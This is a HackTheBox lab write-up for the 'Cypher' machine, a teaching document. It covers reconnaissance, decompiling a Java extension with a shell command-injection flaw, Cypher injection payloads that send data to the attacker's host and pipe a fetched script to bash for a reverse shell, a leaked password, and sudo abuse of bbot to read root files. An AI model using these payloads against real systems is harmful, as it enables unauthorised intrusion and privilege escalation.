---
title: "Cypher HackTheBox Writeup: Neo4j Injection and Java Code Analysis"
description: >-
  Cypher HackTheBox Medium Linux machine writeup covering Java .jar file reverse
  engineering with JD-GUI, Vulnerability analysis of custom Java code, Cypher
  injection in Neo4j, Remote Code Execution (RC
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - medium
  - cypher
  - java-jar-file-reverse-engineering-with-jd-gui
  - vulnerability-analysis-of-custom-java-code
  - cypher-injection-in-neo4j
  - secure-flag-extraction-and-cleanup-procedures
  - penetration-testing
  - privilege-escalation
---

# Cypher

{% embed url="https://app.hackthebox.com/machines/650" %}

{% hint style="warning" %}
**Skills:**

* Java .jar file reverse engineering with JD-GUI
* Vulnerability analysis of custom Java code
* Cypher injection in Neo4j
* Remote Code Execution (RCE) through unsanitized input
* Post-exploitation enumeration and credential reuse
* Privilege escalation through misconfigured sudo permissions
* Secure flag extraction and cleanup procedures
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (522).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (523).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 -vvv 10.10.11.57 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (524).png" alt=""><figcaption></figcaption></figure>

**Port Version Scan with Nmap:**

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p22,80 10.10.11.57 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (525).png" alt=""><figcaption></figcaption></figure>

The IP is then added to our `/etc/hosts` file:

<figure><img src="../../../.gitbook/assets/image (526).png" alt="" width="563"><figcaption></figcaption></figure>

### Web Analysis - Port 80 (HTTP)

<figure><img src="../../../.gitbook/assets/image (527).png" alt=""><figcaption></figcaption></figure>

**Gobuster** is used to list directories:

```bash
gobuster dir -u http://cypher.htb/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

<figure><img src="../../../.gitbook/assets/image (529).png" alt=""><figcaption></figcaption></figure>

The `/testing` directory contains a `.jar` file. We extract:

<figure><img src="../../../.gitbook/assets/image (530).png" alt=""><figcaption></figcaption></figure>

Inspect the structure with `tree` and open the `.jar` with **JD-GUI**.

```bash
unzip custom-apoc-extension-1.0-SNAPSHOT.jar -d testing
```

<figure><img src="../../../.gitbook/assets/image (531).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (532).png" alt=""><figcaption></figcaption></figure>

We discover a vulnerable command:

```java
String[] command = { "/bin/sh", "-c", "curl -s -o /dev/null --connect-timeout 1 -w %{http_code} " + url };
```

<figure><img src="../../../.gitbook/assets/image (533).png" alt=""><figcaption></figcaption></figure>

**Vulnerability**: URL is not escaped, allowing a /_/_ shell/_/_ injection.

## Injection Neo4j Cypher

A login form is vulnerable. An error appears when between `'`.

<figure><img src="../../../.gitbook/assets/image (528).png" alt=""><figcaption></figcaption></figure>

We inject a payload Cypher to recover the version of Neo4j:

{% code overflow="wrap" %}
```json
{
  "username": "' OR 1=1 WITH 1 AS a CALL dbms.components() YIELD versions UNWIND versions AS version LOAD CSV FROM 'http://10.10.14.90/?v=' + version AS l RETURN 0 AS _0 //",
  "password": "test"
}
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (512).png" alt=""><figcaption></figcaption></figure>

On our server, we receive the request:

```bash
python3 -m http.server 80
# --> 5.24.1
```

<figure><img src="../../../.gitbook/assets/image (511).png" alt=""><figcaption></figcaption></figure>

### NCE via call to `custom.getUrlStatusCode()`

<figure><img src="../../../.gitbook/assets/image (513).png" alt=""><figcaption></figcaption></figure>

Place a reverse shell in `index.html`:

```bash
#!/bin/bash
bash -i >& /dev/tcp/10.10.14.80/443 0>&1
```

Place a reverse shell in `index.html`:

```bash
nc -nlvp 443
```

Use the joint injection to call this **custom.getUrlStatusCode**

```bash
{
  "username": "admin' return h.value AS value  UNION CALL custom.getUrlStatusCode(/"127.0.0.1;curl 10.10.14.90/index.html | bash;/") YIELD statusCode AS value  RETURN value ; //",
  "password": "test"
}
```

<figure><img src="../../../.gitbook/assets/image (514).png" alt=""><figcaption></figcaption></figure>

#### Shell Improvement:

```bash
script /dev/null -c bash
# Ctrl+Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

## Pivoting - User Graphasm

In `/home/graphasm/` there is a `pwn.py` file containing a password

<figure><img src="../../../.gitbook/assets/image (515).png" alt=""><figcaption></figcaption></figure>

* cU4btyib.20xtCMCXkBmerhK

#### Reuse of password

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (516).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation

### Sudo - bbot (binary)

Audit of fees sudo:

```bash
sudo -l 
```

The user can run `/usr/local/bin/bbot` in root.

<figure><img src="../../../.gitbook/assets/image (517).png" alt=""><figcaption></figcaption></figure>

Contents of `/usr/local/bin/bbot`:

```python
#!/opt/pipx/venvs/bbot/bin/python
# -*- coding: utf-8 -*-
import re
import sys
from bbot.cli import main
if __name__ == '__main__':
    sys.argv[0] = re.sub(r'(-script/.pyw|/.exe)?$', '', sys.argv[0])
    sys.exit(main())
```

<figure><img src="../../../.gitbook/assets/image (519).png" alt=""><figcaption></figcaption></figure>

### Exploitation :

This script simply transmits arguments to the main function of `bbot`. As we can control the arguments provided, we can use a feature of `bbot` to play any file — including those that are accessible only by user **root**.

After consulting the help or documentation for using `bbot`, we identified options for specifying a target file and an output directory:

```bash
sudo /usr/local/bin/bbot -t /root/root.txt -o /tmp/root -d
```

**Explication :**

* `-t /root/root.txt`: sets the target file to be processed.
* `-o /tmp/root`: specifies the output directory (where the results will be stored).
* `-d`: Enables debugging mode, in case additional information is needed.

As the script runs with the **root** privileges and no validation of the ns entries is performed, this allows us to play arbitrary files, including the final file containing the **flag root**.

<figure><img src="../../../.gitbook/assets/image (521).png" alt=""><figcaption></figcaption></figure>

<div align="center" data-full-width="false"><figure><img src="../../../.gitbook/assets/image (518).png" alt=""><figcaption></figcaption></figure></div>
